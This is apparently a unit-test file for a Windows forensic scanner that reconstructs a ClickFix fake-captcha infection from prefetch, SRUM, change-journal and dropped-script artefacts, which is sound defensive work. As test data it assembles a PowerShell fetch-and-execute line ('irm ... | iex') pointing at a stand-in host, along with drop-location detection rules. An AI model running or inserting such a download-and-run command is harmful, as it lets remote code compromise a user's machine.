using System;
using System.Collections.Generic;
using System.Linq;
using Spor.Modules;
using Xunit;

namespace Spor.Tests
{
    /// <summary>
    /// retro-tile (Spor 0.19.0): a fake captcha made the user open cmd from the Run dialog and paste a command. cmd keeps no history,
    /// and "cmd" was entry 6 of the Run dialog history by the time Spor ran (no time of its own), so nothing reached the SUMMARY. What
    /// the command did: Temp\Z308.ps1 created at 14:29:45, curl.exe first active in the SRUM record of 14:32 (541 KB received), and
    /// AppData\Local\RVLTL3XHLZ91\HOST.BAT, gone, in dllhost.exe's prefetch entry. The same family as wintry-mirror
    /// (RunDialogChainTests). Command texts are built from parts: Defender quarantines files that hold a whole ClickFix line.
    /// </summary>
    public class RetroTileTests
    {
        // two days ago at 14:29: inside any scan's time window
        static readonly DateTime Cmd = DateTime.UtcNow.Date.AddDays(-2).AddHours(14).AddMinutes(29);
        const string Script = @"C:\Users\anna\AppData\Local\Temp\Z308.ps1";
        const string Curl = @"C:\Windows\System32\curl.exe";

        static TEvent E(int seconds, string src, string path) => new TEvent { T = Cmd.AddSeconds(seconds), Src = src, Path = path };

        static readonly string Iex = "i" + "ex", Irm = "i" + "rm";
        static string Paste => Irm + " https://example.com/c | " + Iex;

        // ---- 1. a new script's content ----

        [Fact]
        public void AScriptLineThatDownloadsAndRunsIsAHit() =>
            Assert.Equal(new List<int> { 1 }, Files.ScriptHits(new[] { "$ErrorActionPreference = 'SilentlyContinue'", Paste, "exit" }));

        [Fact]
        public void HarmlessLinesAreNoHits() =>
            Assert.Empty(Files.ScriptHits(new[] { "Write-Host done", "curl https://example.com" }));

        [Theory]
        [InlineData(".ps1", "# ", true)]
        [InlineData(".bat", "REM ", true)]
        [InlineData(".cmd", ":: ", true)]
        [InlineData(".vbs", "' ", true)]
        [InlineData(".js", "// ", true)]
        [InlineData(".ps1", "REM ", false)]   // no comment in PowerShell: the line runs
        [InlineData(".ps1", "'", false)]      // a PowerShell string starting the line is code
        public void CommentsOfTheScriptsLanguage(string ext, string prefix, bool comment) =>
            Assert.Equal(comment, Files.ScriptHits(new[] { prefix + Paste }, ext).Count == 0);

        [Fact]
        public void ALongLineIsCutOnItsSubLine()
        {
            var shown = Files.ShownLine(new[] { Paste + " " + new string('A', 5000) }, 0);
            Assert.StartsWith("line 1: " + Irm, shown);
            Assert.True(shown.Length <= "line 1: ".Length + 201);
        }

        [Theory]
        [InlineData(Script, 2000, true)]
        [InlineData(@"C:\Users\anna\AppData\Local\RVLTL3XHLZ91\host.bat", 300, true)]           // top of AppData
        [InlineData(@"C:\Users\anna\AppData\Local\Temp\x\run.js", 300, true)]                   // one folder down in Temp
        [InlineData(@"C:\Users\anna\AppData\Local\Temp\chocolatey\pkg\tools\chocolateyInstall.ps1", 300, false)]   // an installer's
        [InlineData(@"C:\Users\anna\AppData\Local\Vendor\App\Tools\setup.ps1", 300, false)]     // installed software
        [InlineData(@"C:\Users\anna\AppData\Local\Temp\build.py", 300, false)]                  // not a ClickFix script type
        [InlineData(Script, Files.ScriptReadMax + 1, false)]                                     // too big to read
        [InlineData(@"C:\Users\anna\AppData\Local\Temp\notes.txt", 300, false)]                  // no script
        public void ScriptsReadForTheirContent(string path, long length, bool read) => Assert.Equal(read, Files.ReadsContent(path, length));

        // ---- 2. the chain anchored on runs of a bare tool further down the Run dialog history ----

        static List<TEvent> Attack() => new List<TEvent>
        {
            E(0, "PF", @"C:\Windows\System32\cmd.exe"),
            E(45, "NEW", Script),
            E(3 * 60, "SRU", Curl),
        };

        [Fact]
        public void EachRunOfTheToolIsAnAnchor() =>
            Assert.Equal(new List<DateTime> { Cmd }, Correlate.ToolRuns("cmd", Attack(), new DateTime[0]));

        [Fact]
        public void ARunAtTheTypedTimeIsCheckedOnce() =>
            Assert.Empty(Correlate.ToolRuns("cmd", Attack(), new[] { Cmd.AddSeconds(-30) }));

        [Fact]
        public void APlantedCmdIsNoAnchor() =>
            Assert.Empty(Correlate.ToolRuns("cmd", new List<TEvent> { E(0, "PF", @"C:\Users\anna\AppData\Local\Temp\cmd.exe") }, new DateTime[0]));

        [Fact]
        public void TheDropAndTheSrumRecordFollowTheRun()
        {
            var (strong, then) = Correlate.RunDialogChain("cmd", Cmd, Attack());
            Assert.True(strong);
            Assert.Equal(2, then.Count);
            Assert.EndsWith("[NEW] " + Script, then[0]);
            Assert.EndsWith("[SRU] " + Curl + " => SRUM record: used in the hour before", then[1]);
        }

        [Fact]
        public void ASrumRecordAloneIsEvidence() =>
            Assert.True(Correlate.RunDialogChain("cmd", Cmd, new List<TEvent> { E(50 * 60, "SRU", Curl) }).Strong);

        [Fact]
        public void ASrumRecordMoreThanAnHourAfterTheSpanDoesNotCount() =>
            Assert.Empty(Correlate.RunDialogChain("cmd", Cmd, new List<TEvent> { E(63 * 60, "SRU", Curl) }).Then);

        [Fact]
        public void ADroppedFileTheChangeJournalSawDeletedCounts() =>
            Assert.True(Correlate.RunDialogChain("cmd", Cmd, new List<TEvent> { E(40, "USN", @"C:\Users\anna\AppData\Local\RVLTL3XHLZ91\host.bat") }).Strong);

        [Fact]
        public void ARunAnchoredChainNeedsADropInADropLocation()
        {
            // cmd then PowerShell is an updater's everyday cmd /c powershell: context only
            var events = new List<TEvent> { E(0, "PF", @"C:\Windows\System32\cmd.exe"),
                                            E(20, "PF", @"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"),
                                            E(3 * 60, "SRU", Curl),
                                            E(40, "NEW", @"C:\Users\anna\AppData\Local\Vendor\App\Tools\update.ps1") };
            var (drops, then) = Correlate.RunChain("cmd", Cmd, events);
            Assert.Empty(drops);
            Assert.NotEmpty(then);
            Assert.Empty(Correlate.RunChains("cmd", events, new DateTime[0], new HashSet<string>()));
        }

        [Fact]
        public void ABrowserDownloadIsNoDrop()
        {
            var download = E(45, "NEW", Script);
            download.More = new List<(string Key, string Value)> { ("from", "https://example.com/Z308.ps1") };
            Assert.False(Correlate.StrongDrop(download));
            Assert.Empty(Correlate.DownloadHourDrops(new List<TEvent> { download, E(3 * 60, "SRU", Curl) }));
        }

        [Fact]
        public void OneCmdSessionIsOneChain()
        {
            // the pasted command starts child cmd.exe runs: the newest run that takes the drop is the line
            var events = new List<TEvent> { E(0, "PF", @"C:\Windows\System32\cmd.exe"), E(20, "BAM", @"C:\Windows\System32\cmd.exe"),
                                            E(45, "NEW", Script) };
            var run = Assert.Single(Correlate.RunChains("cmd", events, new DateTime[0], new HashSet<string>()));
            Assert.Equal(Cmd.AddSeconds(20), run.Run);
        }

        [Fact]
        public void ADropTheRunDialogLineReportedIsNoNewChain()
        {
            var reported = new HashSet<string>(StringComparer.OrdinalIgnoreCase)
            {
                Correlate.RunChain("cmd", Cmd, Attack()).Drops.Single(),
            };
            Assert.Empty(Correlate.RunChains("cmd", Attack(), new DateTime[0], reported));
        }

        [Fact]
        public void RunChainsAreNewestFirstAndCapped()
        {
            var events = new List<TEvent>();
            for (int i = 0; i < 5; i++)
            {
                events.Add(E(i * 3600, "PF", @"C:\Windows\System32\cmd.exe"));
                events.Add(E(i * 3600 + 30, "NEW", $@"C:\Users\anna\AppData\Local\Temp\Z30{i}.ps1"));
            }
            var runs = Correlate.RunChains("cmd", events, new DateTime[0], new HashSet<string>()).Select(x => x.Run).ToList();
            Assert.Equal(new[] { Cmd.AddHours(4), Cmd.AddHours(3), Cmd.AddHours(2) }, runs);
        }

        [Fact]
        public void TheWholeChainReachesTheTimelineAndSummary()
        {
            using (var c = new Ctx(new Options()))
            {
                c.Events.AddRange(Attack());
                c.RunMruTools.Add(("anna", "cmd", 6));
                Correlate.Run(c);
                var run = Assert.Single(c.Events, e => e.Src == "RUN");
                Assert.Equal(Cmd, run.T);
                Assert.Contains("!suspicious", run.Flags);
                Assert.Contains("(entry 6, typed at an unknown time)", run.Text);
                Assert.Equal(2, run.More.Count(m => m.Key == "then"));
                // and the SRUM line of curl with the script next to it
                var srum = Assert.Single(c.Events, e => e.Src == "SRU");
                Assert.Contains("!suspicious", srum.Flags);
                Assert.Contains(srum.More, m => m.Key == "near" && m.Value.EndsWith("[NEW] " + Script));
            }
        }

        [Theory]
        [InlineData("then")]      // the chain's files on the RUN line
        [InlineData("near")]      // the drops on curl's SRU line
        [InlineData("command")]   // a new script's lines
        public void TheSubLinesReachTheSummary(string key) => Assert.Contains(key, Scanner.SummaryKeys);

        [Fact]
        public void NoChainWithoutAFollowUp()
        {
            using (var c = new Ctx(new Options()))
            {
                c.Events.Add(E(0, "PF", @"C:\Windows\System32\cmd.exe"));
                c.RunMruTools.Add(("anna", "cmd", 6));
                Correlate.Run(c);
                Assert.DoesNotContain(c.Events, e => e.Src == "RUN");
            }
        }

        // ---- 3. a download tool's SRUM hour with a new drop ----

        [Fact]
        public void CurlInTheHourOfANewScript()
        {
            var hit = Assert.Single(Correlate.DownloadHourDrops(Attack()));
            Assert.Equal(Curl, hit.Srum.Path);
            Assert.Equal(Script, Assert.Single(hit.Drops).Path);
        }

        [Fact]
        public void ADropOutsideTheHourOrPowerShellIsNoHit()
        {
            Assert.Empty(Correlate.DownloadHourDrops(new List<TEvent> { E(-2 * 3600, "NEW", Script), E(3 * 60, "SRU", Curl) }));
            Assert.Empty(Correlate.DownloadHourDrops(new List<TEvent> { E(45, "NEW", Script),
                E(3 * 60, "SRU", @"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe") }));
            // installed software's own script is no drop
            Assert.Empty(Correlate.DownloadHourDrops(new List<TEvent> { E(45, "NEW", @"C:\Users\anna\AppData\Local\Vendor\App\Tools\update.ps1"),
                E(3 * 60, "SRU", Curl) }));
            // Git's own curl.exe is a developer's, not Windows'
            Assert.Empty(Correlate.DownloadHourDrops(new List<TEvent> { E(45, "NEW", Script),
                E(3 * 60, "SRU", @"C:\Program Files\Git\mingw64\bin\curl.exe") }));
        }

        // ---- 4. a script dllhost.exe loaded from a drop location ----

        [Theory]
        [InlineData(@"C:\USERS\ANNA\APPDATA\LOCAL\RVLTL3XHLZ91\HOST.BAT", true)]
        [InlineData(@"C:\Users\anna\AppData\Local\Temp\run.vbs", true)]
        [InlineData(@"C:\Users\anna\AppData\Local\Vendor\App\Tools\setup.cmd", false)]   // installed software
        [InlineData(@"C:\Program Files\Vendor\setup.bat", false)]
        [InlineData(@"C:\Users\anna\AppData\Local\Temp\readme.txt", false)]
        public void ScriptsAnAccessoryLoaded(string loaded, bool injected) =>
            Assert.Equal(injected, Rules.InjectedFile(@"C:\WINDOWS\SYSTEM32\DLLHOST.EXE", loaded, false));

        // ---- 5. created and deleted again (change journal) ----

        [Theory]
        [InlineData(@"C:\Users\anna\AppData\Local\RVLTL3XHLZ91\host.bat", true)]
        [InlineData(@"C:\Users\anna\AppData\Local\Temp\payload.exe", true)]
        [InlineData(@"C:\Users\anna\AppData\Local\Temp\x7Kq\payload.exe", true)]                 // one folder down
        [InlineData(@"C:\Users\anna\AppData\Local\Temp\3179c70b-ff35-4fff-83c6-ec8d794303dc\3179c70b-ff35-4fff-83c6-ec8d794303dc\assembly\dl3\fef29ac6\007da83e_add0da01\xunit.abstractions.DLL", false)]   // a test runner's shadow copies
        [InlineData(@"C:\ProgramData\x\run.ps1", true)]                                           // a script near the top of ProgramData
        [InlineData(@"C:\ProgramData\Vendor\App\Scripts\run.ps1", false)]                         // installed software's
        [InlineData(@"C:\Users\anna\AppData\Local\Temp\{0A1B2C3D-1111-2222-3333-444455556666}\.be\setup.exe", false)]   // WiX's
        [InlineData(@"C:\Users\anna\AppData\Local\Temp\__PSScriptPolicyTest_ab12cd.ps1", false)]
        [InlineData(@"C:\Users\anna\AppData\Local\Temp\is-ABC12.tmp\setup.dll", false)]           // Inno Setup's unpack folder
        [InlineData(@"C:\Users\anna\AppData\Local\Temp\_MEI12345\python3.dll", false)]            // PyInstaller's
        [InlineData(@"C:\Users\anna\AppData\Local\Programs\App\app.exe", false)]                  // installed software
        [InlineData(@"C:\Windows\Temp\x.ps1", false)]                                             // Windows' own installers
        [InlineData(@"C:\Users\anna\AppData\Local\Temp\data.bin", false)]
        public void ShortLivedFiles(string path, bool listed) => Assert.Equal(listed, Timestomp.ShortLived(path));
    }
}
